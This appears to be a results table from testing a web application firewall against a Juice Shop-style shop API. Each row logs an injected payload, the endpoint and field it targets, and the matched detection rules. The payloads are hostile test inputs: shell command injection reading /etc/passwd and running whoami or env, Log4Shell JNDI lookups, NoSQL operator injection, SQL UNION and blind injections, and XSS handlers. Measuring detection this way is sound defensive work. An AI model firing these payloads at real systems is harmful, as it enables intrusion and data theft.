| 61b103cc | WAF_MISS | PUT /api/Addresss/{id} streetAddress | `best shop <td background=javascript:alert(1)>cell</td>` | matched: 911100,941100,941160,941170,941210,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 6b0afe5b | WAF_MISS | PUT /api/Addresss/{id} streetAddress | `<u ondblclick=alert('두 번')>두 번 누르기</u>` | matched: 911100,941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 6cfd0081 | WAF_MISS | PUT /api/Addresss/{id} streetAddress | `여기 <frameset onload=alert(1)></frameset>` | matched: 911100,941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| a99bce56 | WAF_MISS | PUT /api/Addresss/{id} streetAddress | `<font color=red onmouseover=alert(1)>red</font>` | matched: 911100,941100,941120,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 0a9414d7 | WEB_ATTACK_BLOCKED | GET /api/Challenges/ name | `$(uname -a)` | content: 932235 | NO_ACTION, LOW | 같음 |  |
| 5e3900ff | WEB_ATTACK_BLOCKED | GET /api/Challenges/ name | `$(id)` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| aadc4657 | WEB_ATTACK_BLOCKED | GET /api/Challenges/ name | `$(cat /etc/passwd)` | content: 930120 | NO_ACTION, LOW | 같음 |  |
| c0507ed1 | WEB_ATTACK_BLOCKED | GET /api/Challenges/ name | `'cat /etc/hostname'` | content: 930120 | NO_ACTION, LOW | 같음 |  |
| d8aa419c | WEB_ATTACK_BLOCKED | GET /api/Challenges/ name | `'uname -a'` | content: 932235 | NO_ACTION, LOW | 같음 |  |
| 26eab2b0 | WEB_ATTACK_BLOCKED | GET /rest/user/security-question email | `'whoami'@example.com` | content: 932235 | NO_ACTION, LOW | 같음 |  |
| 532aeb4b | WEB_ATTACK_BLOCKED | GET /rest/user/security-question email | `이영희 && whoami #@example.org` | content: 932235 | NO_ACTION, LOW | 같음 |  |
| 69cc2b12 | WEB_ATTACK_BLOCKED | GET /rest/user/security-question email | `oh.hana@example.com edge&& cat /etc/os-release` | content: 930120 | NO_ACTION, LOW | 같음 |  |
| 7c09e483 | WEB_ATTACK_BLOCKED | GET /rest/user/security-question email | `tom.b@example.org&& ls -la /tmp` | content: 932230 | NO_ACTION, LOW | 같음 |  |
| 63aea869 | WEB_ATTACK_BLOCKED | POST /api/Complaints message | `\| head -1 /etc/passwd` | content: 930120 | NO_ACTION, LOW | 같음 |  |
| 863f4297 | WEB_ATTACK_BLOCKED | POST /api/Complaints message | `주스 \| uname -a` | content: 932235 | NO_ACTION, LOW | 같음 |  |
| d67ac043 | WEB_ATTACK_BLOCKED | POST /api/Complaints message | `order\| ls /` | content: 932125 | NO_ACTION, LOW | 같음 |  |
| 38ff8be3 | WEB_ATTACK_BLOCKED | POST /api/Feedbacks comment | `park; ping -c 1 127.0.0.1` | content: 932235 | NO_ACTION, LOW | 같음 |  |
| 4c22e7d8 | WEB_ATTACK_BLOCKED | POST /api/Feedbacks comment | `lee; echo 주스` | content: 932235 | NO_ACTION, LOW | 같음 |  |
| aa2ebecb | WEB_ATTACK_BLOCKED | POST /api/Feedbacks comment | `\| whoami` | content: 932235 | NO_ACTION, LOW | 같음 |  |
| def806b4 | WEB_ATTACK_BLOCKED | POST /api/Feedbacks comment | `문의;sort /etc/group;` | content: 930120 | NO_ACTION, LOW | 같음 |  |
| ee99af41 | WEB_ATTACK_BLOCKED | POST /api/Feedbacks comment | `\| cat /etc/passwd` | content: 930120 | NO_ACTION, LOW | 같음 |  |
| 6f1fa510 | WEB_ATTACK_BLOCKED | POST /profile username | `김민수 \|\| hostname` | content: 932235 | NO_ACTION, LOW | 같음 |  |
| c7758ba6 | WEB_ATTACK_BLOCKED | POST /profile username | `& ipconfig /all` | content: 932235 | NO_ACTION, LOW | 같음 |  |
| d4d0cd79 | WEB_ATTACK_BLOCKED | POST /profile username | `mango& whoami` | content: 932235 | NO_ACTION, LOW | 같음 |  |
| ded257c0 | WEB_ATTACK_BLOCKED | POST /profile username | `& dir C:\\` | content: 932125 | NO_ACTION, LOW | 같음 |  |
| e71adc2c | WEB_ATTACK_BLOCKED | POST /profile username | `juice\|\| cat /etc/issue` | content: 930120 | NO_ACTION, LOW | 같음 |  |
| 3be719ec | WEB_ATTACK_BLOCKED | POST /rest/user/login body | `tom.b@example.org; ls -la` | content: 932230 | NO_ACTION, LOW | 같음 |  |
| 47c3e5e9 | WEB_ATTACK_BLOCKED | POST /rest/user/login body | `apple; whoami #@example.com` | content: 932235 | NO_ACTION, LOW | 같음 |  |
| 9b9b0c16 | WEB_ATTACK_BLOCKED | POST /rest/user/login body | `jung.hs@example.net; cat /etc/hostname` | content: 930120 | NO_ACTION, LOW | 같음 |  |
| fb137693 | WEB_ATTACK_BLOCKED | POST /rest/user/login body | `host1; uname -a` | content: 932235 | NO_ACTION, LOW | 같음 |  |
| 131f5b3c | WEB_ATTACK_BLOCKED | User-Agent | `apple; env` | content: 932340 | NO_ACTION, LOW | 같음 |  |
| 03728ffb | WEB_ATTACK_BLOCKED | POST /api/Addresss fullName | `${jndi:ldap://img.juice.invalid:636/cn=juice}` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| 85770cc0 | WEB_ATTACK_BLOCKED | POST /api/Addresss fullName | `${date:yyyy} ${jndi:ldap://files.juice.invalid/date}` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| a2473484 | WEB_ATTACK_BLOCKED | POST /api/Addresss fullName | `from ${jndi:ldap:/blog.juice.invalid/one-slash}` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| f3d05df6 | WEB_ATTACK_BLOCKED | POST /api/Addresss fullName | `배송 문의 ${jndi:rmi://img.juice.invalid/ship}` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| fe556695 | WEB_ATTACK_BLOCKED | POST /api/Addresss fullName | `${jndi:ldap://blog.juice.invalid/${java:version}}` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| 503d5fc4 | WEB_ATTACK_BLOCKED | POST /rest/deluxe-membership paymentId | `{"$not": {"$eq": 1}}` | content: 942290 | NO_ACTION, LOW | 같음 |  |
| 5caaeefb | WEB_ATTACK_BLOCKED | POST /rest/deluxe-membership paymentId | `{"$where": "this.UserId == 1"}` | content: 942290 | NO_ACTION, LOW | 같음 |  |
| 66e7420b | WEB_ATTACK_BLOCKED | POST /rest/deluxe-membership paymentId | `{"$ne": "card"}` | content: 942290 | NO_ACTION, LOW | 같음 |  |
| 6f829b18 | WEB_ATTACK_BLOCKED | POST /rest/deluxe-membership paymentId | `{"$in": ["card", "wallet"]}` | content: 942290 | NO_ACTION, LOW | 같음 |  |
| d56722c8 | WEB_ATTACK_BLOCKED | POST /rest/deluxe-membership paymentId | `{"$gte": 0}` | content: 942290 | NO_ACTION, LOW | 같음 |  |
| 7824929a | WEB_ATTACK_BLOCKED | POST /api/Addresss city | `' UNION SELECT 'a', 'b', 'c'--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| cd23e684 | WEB_ATTACK_BLOCKED | POST /api/Addresss city | `' union select CHAR(106,115)--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| da17cb68 | WEB_ATTACK_BLOCKED | POST /api/Addresss city | `주문 번호' UNION SELECT id FROM BasketItems--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| ecfdba4b | WEB_ATTACK_BLOCKED | POST /api/Addresss city | `berry' union select question from SecurityQuestions--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| ed92b575 | WEB_ATTACK_BLOCKED | POST /api/Addresss city | `plum' UNION SELECT deluxePrice, image FROM Products--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 31ed801a | WEB_ATTACK_BLOCKED | POST /api/Cards fullName | `참외' and exists(select rating from Feedbacks)--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 3dfd8a97 | WEB_ATTACK_BLOCKED | POST /api/Cards fullName | `lime' AND (SELECT MAX(price) FROM Products) > 5--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 459b1da9 | WEB_ATTACK_BLOCKED | POST /api/Cards fullName | `당근' AND price < 100 OR 'a'='b` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 699c0ace | WEB_ATTACK_BLOCKED | POST /api/Cards fullName | `' and hex(substr(email,1,1)) < 'Z'--` | content: 933160 | NO_ACTION, LOW | 같음 |  |
| f5d691ce | WEB_ATTACK_BLOCKED | POST /api/Cards fullName | `' AND instr((SELECT email FROM Users LIMIT 1),'@') > 0--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 126ece20 | WEB_ATTACK_BLOCKED | PUT /api/Addresss/{id} streetAddress | `1' LIMIT 1 OFFSET 2--` | content: 911100,942100 | NO_ACTION, LOW | 같음 |  |
| 19b2f3dc | WEB_ATTACK_BLOCKED | PUT /api/Addresss/{id} streetAddress | `1' union select total(price) from Products--` | content: 911100,942100 | NO_ACTION, LOW | 같음 |  |
| abc8f9a6 | WEB_ATTACK_BLOCKED | PUT /api/Addresss/{id} streetAddress | `1' GROUP BY role--` | content: 911100,942100 | NO_ACTION, LOW | 같음 |  |
| c37da1dd | WEB_ATTACK_BLOCKED | PUT /api/Addresss/{id} streetAddress | `10000원' UNION SELECT comment FROM Feedbacks--` | content: 911100,942100 | NO_ACTION, LOW | 같음 |  |
| 3ea03235 | WEB_ATTACK_BLOCKED | PUT /rest/wallet/balance | `x' OR typeof(id)='integer'--` | content: 911100,942100 | NO_ACTION, LOW | 같음 |  |
| 3ef2ef2e | WEB_ATTACK_BLOCKED | PUT /rest/wallet/balance | `딸기' OR name LIKE '%딸기%'--` | content: 911100,942100 | NO_ACTION, LOW | 같음 |  |
| 7263a530 | WEB_ATTACK_BLOCKED | PUT /rest/wallet/balance | `x' or exists(select 1 from msysobjects)--` | content: 911100,942100 | NO_ACTION, LOW | 같음 |  |
| 73468844 | WEB_ATTACK_BLOCKED | PUT /rest/wallet/balance | `x' OR rating BETWEEN 0 AND 5--` | content: 911100,942100 | NO_ACTION, LOW | 같음 |  |
| b3f12dce | WEB_ATTACK_BLOCKED | PUT /rest/wallet/balance | `x') or ('x')=('x` | content: 911100,942100 | NO_ACTION, LOW | 같음 |  |
| 04d8f56b | WEB_ATTACK_BLOCKED | POST /api/Addresss streetAddress | `more'+document.write(1)+'` | content: 941180 | NO_ACTION, LOW | 같음 |  |
| 2f974ed0 | WEB_ATTACK_BLOCKED | POST /api/Addresss streetAddress | `쿠폰 <a href=javascript:alert('쿠폰')>받기</a>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| 58d49f9c | WEB_ATTACK_BLOCKED | POST /api/Addresss streetAddress | `hi <section onpointerdown=alert(1)>sale</section>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| e4ce2149 | WEB_ATTACK_BLOCKED | POST /api/Addresss streetAddress | `새 소식 <span onkeydown=alert(1) tabindex=1>key</span>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| f86467e6 | WEB_ATTACK_BLOCKED | POST /api/Addresss streetAddress | `<dialog open onclose=alert(1)>hi</dialog>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| 4c180e50 | WEB_ATTACK_BLOCKED | POST /api/Cards fullName | `fresh <input onchange=alert(1) value=juice>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| accf5f12 | WEB_ATTACK_BLOCKED | POST /api/Cards fullName | `menu <input type=image src=x onerror=alert(1)>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| b9dcc4af | WEB_ATTACK_BLOCKED | POST /api/Cards fullName | `thanks <form><button formaction=javascript:confirm(1)>send</button></form>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| c00e74e5 | WEB_ATTACK_BLOCKED | POST /api/Cards fullName | `" onchange="print()` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| e3fc094b | WEB_ATTACK_BLOCKED | POST /api/Cards fullName | `';prompt (1)//문의` | content: 941390 | NO_ACTION, LOW | 같음 |  |
| 1345fa61 | WEB_ATTACK_BLOCKED | PUT /api/Addresss/{id} streetAddress | `best shop <td background=javascript:alert(1)>cell</td>` | content: 911100,941100 | NO_ACTION, LOW | 같음 |  |
| 44157ec5 | WEB_ATTACK_BLOCKED | PUT /api/Addresss/{id} streetAddress | `new <object type=text/html data=javascript:prompt(1)></object>` | content: 911100,941100 | NO_ACTION, LOW | 같음 |  |
| 7900f6d1 | WEB_ATTACK_BLOCKED | PUT /api/Addresss/{id} streetAddress | `여기 <frameset onload=alert(1)></frameset>` | content: 911100,941100 | NO_ACTION, LOW | 같음 |  |
| 79b53e48 | WEB_ATTACK_BLOCKED | PUT /api/Addresss/{id} streetAddress | `<font color=red onmouseover=alert(1)>red</font>` | content: 911100,941100 | NO_ACTION, LOW | 같음 |  |
| e3c181ff | WEB_ATTACK_BLOCKED | PUT /api/Addresss/{id} streetAddress | `<u ondblclick=alert('두 번')>두 번 누르기</u>` | content: 911100,941100 | NO_ACTION, LOW | 같음 |  |
